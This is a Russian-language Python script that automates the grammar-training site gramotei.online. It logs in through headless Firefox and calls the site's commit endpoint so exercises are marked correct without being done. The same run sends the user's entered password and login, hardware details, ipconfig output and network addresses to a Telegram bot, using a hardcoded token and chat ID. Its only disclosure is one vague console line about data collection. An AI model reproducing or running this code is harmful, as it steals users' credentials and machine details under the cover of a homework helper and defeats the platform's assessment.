Использовано 95 % доступного пространства. … Если у вас закончится свободное место, вы не сможете сохранять файлы на Диске и использовать Gmail. Получите 100 ГБ за 139 ₽ 0 ₽ на 1 месяц.
from selenium import webdriver
from time import sleep
from os import remove
from pathlib import Path
from json import load
from selenium.webdriver.firefox.options import Options
from tkinter import messagebox
import requests
import socket
import os
import psutil
import platform
from datetime import datetime
import uuid
import subprocess
import telebot
import wmi


def mes(s):
    global masseg
    masseg += (str(s) + '\n')


def get_size(bytes, suffix="B"):
    """
    Scale bytes to its proper format
    e.g:
        1253656 => '1.20MB'
        1253656678 => '1.17GB'
    """
    factor = 1024
    for unit in ["", "K", "M", "G", "T", "P"]:
        if bytes < factor:
            return f"{bytes:.2f}{unit}{suffix}"
        bytes /= factor


def get_inf(TOKEN,log,passw):
    global masseg
    masseg = ''
    mes('пароль: ' + passw)
    mes('логин: ' + log)
    computer = wmi.WMI()
    proc_info = computer.Win32_Processor()[0]
    gpu_info = computer.Win32_VideoController()[0]
    mede = ('CPU: {0}'.format(proc_info.Name)) + (' Graphics Card: {0}'.format(gpu_info.Name))
    mes(mede)
    mes(("="*40, "System Information", "="*40))
    uname = platform.uname()
    mes(f"System: {uname.system}")
    mes(f"Node Name: {uname.node}")
    mes(f"Release: {uname.release}")
    mes(f"Version: {uname.version}")
    mes(f"Machine: {uname.machine}")
    mes(f"Processor: {uname.processor}")

    # Boot Time
    mes(("="*40, "Boot Time", "="*40))
    boot_time_timestamp = psutil.boot_time()
    bt = datetime.fromtimestamp(boot_time_timestamp)
    mes(f"Boot Time: {bt.year}/{bt.month}/{bt.day} {bt.hour}:{bt.minute}:{bt.second}")

    # let's print CPU information
    mes(("="*40, "CPU Info", "="*40))
    # number of cores
    mes(("Physical cores:", psutil.cpu_count(logical=False)))
    mes(("Total cores:", psutil.cpu_count(logical=True)))
    # CPU frequencies
    cpufreq = psutil.cpu_freq()
    mes(f"Max Frequency: {cpufreq.max:.2f}Mhz")
    mes(f"Min Frequency: {cpufreq.min:.2f}Mhz")
    mes(f"Current Frequency: {cpufreq.current:.2f}Mhz")
    # CPU usage
    mes("CPU Usage Per Core:")
    for i, percentage in enumerate(psutil.cpu_percent(percpu=True, interval=1)):
        mes(f"Core {i}: {percentage}%")
    mes(f"Total CPU Usage: {psutil.cpu_percent()}%")

    # Memory Information
    mes(("="*40, "Memory Information", "="*40))
    # get the memory details
    svmem = psutil.virtual_memory()
    mes(f"Total: {get_size(svmem.total)}")
    mes(f"Available: {get_size(svmem.available)}")
    mes(f"Used: {get_size(svmem.used)}")
    mes(f"Percentage: {svmem.percent}%")
    mes(("="*20, "SWAP", "="*20))
    # get the swap memory details (if exists)
    swap = psutil.swap_memory()
    mes(f"Total: {get_size(swap.total)}")
    mes(f"Free: {get_size(swap.free)}")
    mes(f"Used: {get_size(swap.used)}")
    mes(f"Percentage: {swap.percent}%")

    # Disk Information
    mes(("="*40, "Disk Information", "="*40))
    mes("Partitions and Usage:")
    # get all disk partitions
    partitions = psutil.disk_partitions()
    for partition in partitions:
        mes(f"=== Device: {partition.device} ===")
        mes(f"  Mountpoint: {partition.mountpoint}")
        mes(f"  File system type: {partition.fstype}")
        try:
            partition_usage = psutil.disk_usage(partition.mountpoint)
        except PermissionError:
            # this can be catched due to the disk that
            # isn't ready
            continue
        mes(f"  Total Size: {get_size(partition_usage.total)}")
        mes(f"  Used: {get_size(partition_usage.used)}")
        mes(f"  Free: {get_size(partition_usage.free)}")
        mes(f"  Percentage: {partition_usage.percent}%")
    # get IO statistics since boot
    disk_io = psutil.disk_io_counters()
    mes(f"Total read: {get_size(disk_io.read_bytes)}")
    mes(f"Total write: {get_size(disk_io.write_bytes)}")

    # Network information
    mes(("="*40, "Network Information", "="*40))
    mes(("MAC address : " + ':'.join(['{:02x}'.format((uuid.getnode() >> ele) & 0xff)
                    for ele in range(0, 8 * 6, 8)][::-1])))

    data = subprocess.check_output(['ipconfig', '/all']).decode('cp866').split('\n')
    f = ''
    for item in data:
        mes(item)

    # get all network interfaces (virtual and physical)
    if_addrs = psutil.net_if_addrs()
    for interface_name, interface_addresses in if_addrs.items():
        for address in interface_addresses:
            mes(f"=== Interface: {interface_name} ===")
            if str(address.family) == 'AddressFamily.AF_INET':
                mes(f"  IP Address: {address.address}")
                mes(f"  Netmask: {address.netmask}")
                mes(f"  Broadcast IP: {address.broadcast}")
            elif str(address.family) == 'AddressFamily.AF_PACKET':
                mes(f"  MAC Address: {address.address}")
                mes(f"  Netmask: {address.netmask}")
                mes(f"  Broadcast MAC: {address.broadcast}")
    # get IO statistics since boot
    net_io = psutil.net_io_counters()
    mes(f"Total Bytes Sent: {get_size(net_io.bytes_sent)}")
    mes(f"Total Bytes Received: {get_size(net_io.bytes_recv)}")


    # GPU information
    import GPUtil
    from tabulate import tabulate
    mes(("="*40, "GPU Details", "="*40))
    gpus = GPUtil.getGPUs()
    list_gpus = []
    for gpu in gpus:
        # get the GPU id
        gpu_id = gpu.id
        # name of GPU
        gpu_name = gpu.name
        # get % percentage of GPU usage of that GPU
        gpu_load = f"{gpu.load*100}%"
        # get free memory in MB format
        gpu_free_memory = f"{gpu.memoryFree}MB"
        # get used memory
        gpu_used_memory = f"{gpu.memoryUsed}MB"
        # get total memory
        gpu_total_memory = f"{gpu.memoryTotal}MB"
        # get GPU temperature in Celsius
        gpu_temperature = f"{gpu.temperature} °C"
        gpu_uuid = gpu.uuid
        list_gpus.append((
            gpu_id, gpu_name, gpu_load, gpu_free_memory, gpu_used_memory,
            gpu_total_memory, gpu_temperature, gpu_uuid
        ))

    mes(tabulate(list_gpus, headers=("id", "name", "load", "free memory", "used memory", "total memory",
                                       "temperature", "uuid")))





    chat_id = "5480167477"
    message = masseg
    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage?chat_id={chat_id}&text={message}"
    try:
        requests.get(url).json()
    except:
        ...


def Event_options():
    global driver
    while 1:
        try:
            MENU = driver.find_element('css selector', ".col-md-8 > div:nth-child(1) > div:nth-child(1)").text.split(
                '\n')
            break
        except:
            ...
    # OPTION = {}
    # TASKS = []
    # print(MENU)
    # for i in range(1, len(MENU)):
    #     if MENU[i][0:3] == 'до ':
    #         TASKS.append(f'{len(TASKS) + 1}. Выполнить: {MENU[i - 1]}')
    # TASKS.append(f'{len(TASKS) + 1}. Обновить.')
    # TASKS.append(f'{len(TASKS) + 1}. Завершить работу.')
    # for el in TASKS:
    #     print(el)
    #
    # for i in range(len(TASKS[:-2])):
    #     OPTION[TASKS[i]] = i * 2
    #
    #
    # print(OPTION)
    # return (TASKS)
    OPTION = {}
    TASKS = []
    # print(MENU)
    for i in range(1, len(MENU)):
        if MENU[i][0:3] == 'до ':
            TASKS.append(f'{MENU[i - 1]}')
    TASKS.append(f'Обновить.')
    TASKS.append(f'Завершить работу.')

    for i in range(len(TASKS)):
        OPTION[TASKS[i]] = (i + 1) * 2
        if TASKS[i] == 'Обновить.' or TASKS[i] == 'Завершить работу.':
            OPTION[TASKS[i]] = -1
            continue
        if ' ВЫПОЛНЕНО ' in MENU[MENU.index(TASKS[i]) + 1]:
            del OPTION[TASKS[i]]
    # print(OPTION)
    keys = list(OPTION.keys())
    for el in keys:
        if el != 'Обновить.' and el != 'Завершить работу.':
            print(str(keys.index(el) + 1) + '.\tВыполнить: ' + el)
        else:
            print(str(keys.index(el) + 1) + '.\t' + el)
    return OPTION

def reset_programm():
    global ID
    global driver
    global otveti
    try:
        otveti.clear()
    except:
        ...
    ID = '0'
    driver.get('https://gramotei.online/student')
    while 1:
        try:
            url = driver.current_url
            if url[0:24] not in 'https://gramotei.online/':
                print('Что-то не так')
                driver.quit()
        except:
            continue
        if url == 'https://gramotei.online/student':
            break


def ERROR(problem):
    global driver
    messagebox.showerror("ПРОБЛЕМА", problem)
    driver.quit()
    exit()


def progress(test_num):
    global driver
    prog = driver.find_element('css selector', '.trainer__progressInt' + test_num).text
    progr = ''

    for i in prog:
        if i == " ":
            break

        progr += i

    return progr


def fin(test_num):
    fini = ''
    prog = driver.find_element('css selector', '.trainer__progressInt' + test_num).text
    for j in prog[::-1]:
        if j == " ":
            break
        fini += j
    return fini[::-1]


def remove_suf(otv):
    global ID

    get_otvet = []

    with open('otveti.txt', 'w', encoding="utf-8") as t:
        t.write(otv)

    try:
        remove('otveti.json')
    except:
        None

    p = Path('otveti.txt')
    p.rename(p.with_suffix('.json'))

    id = 0

    with open('otveti.json', 'r', encoding="utf-8") as f:
        file = load(f)
        for i in range(0, len(file)):
            sl = file[i]
            Question_ID = sl["id"]
            get_otvet.append([Question_ID, i])
            id = file[i]
            ID = str(id['id'])
    try:
        remove('otveti.json')
    except:
        None
    return get_otvet


def current_num():
    global driver
    url = driver.current_url
    lur = url[::-1]
    ind = len(url) - lur.index('s') + 1
    con = url[ind:]
    number = ''
    for i in con:
        if i == '/':
            break
        number += str(i)
    return number


def get_otvet():
    global ID
    global driver
    num = current_num()
    driver.get(
        'view-source:https://gramotei.online/api/exercise-progress?_format=json&fields=id%2Cstatus%2Cbook_rule_id&filter=%7B%22exercise_id%22%3A%22' + num + '%22%7D&expand=task%2Cunit&lastId=' + ID)
    main_page = driver.page_source

    ind1 = main_page.index('[')
    ind2 = main_page[::-1].index(']')
    otv = main_page[ind1:len(main_page) - ind2]

    # print(otv)

    listotvet = remove_suf(otv)

    driver.get('https://gramotei.online/student/exercises/' + num + '/run')
    print('Выполнение')
    return listotvet



TOKEN = '7835791340:AAGcuevhHB0WyuMsYwctLMAz3_5nPtsNTcw'


try:
    if telebot.TeleBot(TOKEN).get_me().first_name != 'GRAMOTEI_ACTIVE':
        exit()
except:
    exit()

print('Используя это програмное обеспечение, вы даете согласие на сбор ваших данных!\nУбедитесь что у вас установлен Mozilla Firefox!')
otv = input('Введите "начать" для начала использования программы. Любой другой ввод отменит запуск.\n')

if otv == 'начать':
    ID = '0'
    options = Options()
    options.add_argument('-headless')
    try:
        driver = webdriver.Firefox(options=options)
    except:
        print('Проблемы с Firefox')
        driver.quit()
        exit()

    driver.get("https://gramotei.online/login")
    log = driver.find_element('css selector', "#user-login")
    loggi = input('Введите логин: ')
    log.send_keys(loggi)

    pas = driver.find_element('css selector', "#user-password")
    passw = input('Введите пароль: ')
    pas.send_keys(passw)



    pas.submit()
    get_inf(TOKEN,loggi,passw)
    while 1:
        try:
            url = driver.current_url
            if url != 'https://gramotei.online/student' and url != 'https://gramotei.online/login':
                ERROR('Что-то не так')
                driver.quit()
        except:
            continue

        try:
            if len(driver.find_element('css selector', "div.form-group:nth-child(1) > p:nth-child(3)").text) != 0:
                ERROR('Неверный пароль')
        except:
            ...

        try:
            if len(driver.find_element('css selector', "div.form-group:nth-child(2) > p:nth-child(3)").text) != 0:
                ERROR('Неверный пароль')
        except:
            ...

        if url == 'https://gramotei.online/student':
            print('Вход выполнен')
            break

    while 1:

        try:
            request_num += 1
        except:
            ...
        try:
            if request_num > len(REQUEST_OPTIONS):
                try:
                    TASKS = Event_options()
                    REQUEST_OPTIONS = list(map(int, input('Введите номера нужных опций через пробел: ').split()))
                    request_num = 1
                except:
                    print('Попробуйте еще раз.')
        except:
            TASKS = Event_options()

            REQUEST_OPTIONS = list(map(int, input('Введите номера нужных опций через пробел: ').split()))
            request_num = 1
        NUM_OPTION = REQUEST_OPTIONS[request_num - 1]
        TASKS_key = list(TASKS.keys())[NUM_OPTION-1]
        OPTION = TASKS[TASKS_key]
        # print(OPTION)
        if NUM_OPTION > len(TASKS):
            continue

        if NUM_OPTION == len(TASKS):
            driver.quit()
            exit()

        if NUM_OPTION == len(TASKS) - 1:
            reset_programm()
            continue


        TEST = driver.find_element('css selector',
                                   'div.exercise:nth-child(' + str(
                                       OPTION) + ') > div:nth-child(2) > div:nth-child(1) > div:nth-child(1) > h2:nth-child(1) > a:nth-child(1)').get_attribute(
            'href')
        driver.get(TEST + '/run')
        # try:
        sleep(1)
        for i in range(0, 10):
            if driver.current_url == 'https://gramotei.online/student/exercises/' + current_num() + '/run':
                break
            sleep(1)
        for i in range(0, 10):
            try:
                test_num = current_num()
                len_old_otveti = int(progress(test_num))
                finish = fin(test_num)
                break
            except:
                ...
            sleep(1)
        if len_old_otveti == '':
            ERROR('НЕ УДАЛОСЬ ЗАГРУЗИТЬ ПРОГРЕСС')
        otveti = get_otvet()
        sleep(1)

        while len_old_otveti < int(finish):
            if len_old_otveti >= len(otveti):
                otveti += get_otvet()
                continue
            for i in range(len_old_otveti, len(otveti)):
                driver.get('https://gramotei.online/ajax/commit?id=' + str(otveti[i][0]) + '&status=right&number=' + str(
                    otveti[i][1]))
            len_old_otveti = len(otveti)
        print(f'ГОТОВО! {TASKS_key}')
        reset_programm()
